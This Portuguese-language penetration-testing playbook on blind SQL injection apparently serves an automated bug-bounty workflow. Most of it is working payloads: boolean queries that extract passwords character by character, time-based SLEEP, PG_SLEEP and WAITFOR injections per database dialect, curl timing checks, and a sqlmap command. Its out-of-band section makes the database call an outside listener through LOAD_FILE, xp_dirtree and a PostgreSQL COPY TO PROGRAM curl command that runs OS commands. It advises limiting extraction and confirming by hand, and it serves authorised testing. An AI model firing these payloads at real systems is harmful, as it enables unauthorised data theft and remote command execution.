---
title: SQLi — Blind (boolean e time-based) e OOB
tags: [sqli, blind, boolean, time-based, sleep, pg-sleep, waitfor, oob, dns, exfiltracao]
upstream: hexbrainai.com (HackerOne #868436 Mail.ru, #758654 InnoGames, #2209130 Mozilla PG_SLEEP, #403616 Zomato, #995122 DoD Referer, #2051931 inDrive, #592400 Starbucks blind→RCE)
---

# SQLi — blind (boolean e time-based) e OOB

> Quando a resposta não mostra o dado, a prova é o **comportamento**: a página muda
> (boolean) ou demora exatamente o `sleep` (time). Sem diferença reproduzível, não
> há prova.

## Quando usar

- Error/union suprimidos (página genérica, sem reflexo).
- A injeção está confirmada mas não há saída in-band.
- Você precisa extrair dados sem ver o resultado.

## 1. Boolean-based

```sql
' AND 1=1-- -      # resposta A (normal)
' AND 1=2-- -      # resposta B (vazia/diferente)
```

Se A ≠ B de forma **estável**, há blind boolean. Extraia bit a bit:

```sql
' AND SUBSTRING((SELECT database()),1,1)='a'-- -
' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>100-- -
```

## 2. Time-based (por dialeto)

```sql
' AND SLEEP(5)-- -                       # MySQL
'; SELECT PG_SLEEP(5)-- -                # PostgreSQL
' WAITFOR DELAY '0:0:5'-- -              # MSSQL
' AND 1=(SELECT 1 FROM pg_sleep(5))-- -  # PostgreSQL alternativo
```

Mozilla #2209130: `invite_code=xxx');(SELECT 4564 FROM PG_SLEEP(5))--` →
resposta em 5s; 10s → 10s; 20s → 20s. A **escala** do atraso é a prova.

DoD #995122: `Referer: ...q='+(select*from(select(sleep(7*7)))a)+'` → 49ms×7 ≈
49s? (o autor mediu 49.708ms) — o atraso proporcional confirma.

## 3. Confirmar o atraso (evitar falso positivo)

```bash
# baseline
time curl -s "https://ALVO/x?id=1"
# injetado
time curl -s "https://ALVO/x?id=1'%20AND%20SLEEP(5)--%20-"
```

Regras: repita 2–3x; o atraso deve ser **proporcional** ao `sleep` e **ausente**
no baseline. Timeout de rede não escala com o número.

## 4. OOB (out-of-band)

Quando nem tempo é confiável, faça o banco chamar seu listener:

```sql
' AND (SELECT LOAD_FILE('\\\\rce93471.LISTENER\\a'))-- -        # MySQL (Windows/UNC)
' ; COPY (SELECT '') TO PROGRAM 'curl https://LISTENER/rce93471';-- -  # PostgreSQL
' EXEC master..xp_dirtree '\\rce93471.LISTENER\a'-- -           # MSSQL
```

Sinal: DNS/HTTP no listener com caminho único. Ver `sqli-stacked-e-rce`.

## 5. Extrair por blind (script)

Use sqlmap/script com a técnica confirmada:

```bash
sqlmap -u "https://ALVO/x?id=1" --technique=T --dbms=mysql --batch
```

Só após confirmar manualmente — não dispare em massa às cegas.

## 6. Confirmar

| Prova | Como |
|---|---|
| boolean | A≠B estável (1=1 vs 1=2) |
| time | atraso proporcional ao sleep |
| oob | callback no listener |

## Evidência mínima (`record_finding`)

- `endpoint` + `param` + payload.
- `evidence`: baseline vs. injetado com tempos/medições (ex.: 0.2s vs 5.2s; 5s/10s/20s).
- `control_evidence`: o mesmo param sem injeção, sem atraso.
- `confidence`: `high` com OOB/extração; `medium` se só tempo.

## Cobertura (`record_coverage`)

- `boolean` — 1=1 vs 1=2?
- `time` — atraso proporcional?
- `oob` — callback?
- `dialeto` — SLEEP/PG_SLEEP/WAITFOR?

## Falsos positivos e kill signals

- Atraso de timeout de rede (não escala com o `sleep`).
- Diferença por cache/rate limit (não estável).
- WAF bloqueia `SLEEP` (ver `sqli-waf-e-bypass`).
- `sleep` executado mas sem correlação (coincidência) — repita.
- Callback de DNS sem HTTP pode ser resolver/prefetch.

## Orçamento e parada

- Confirme o atraso com 2–3 medições antes de afirmar.
- Prefira OOB quando o tempo é ruidoso.
- Não dumpe a base por blind; prove a técnica e um valor mínimo.
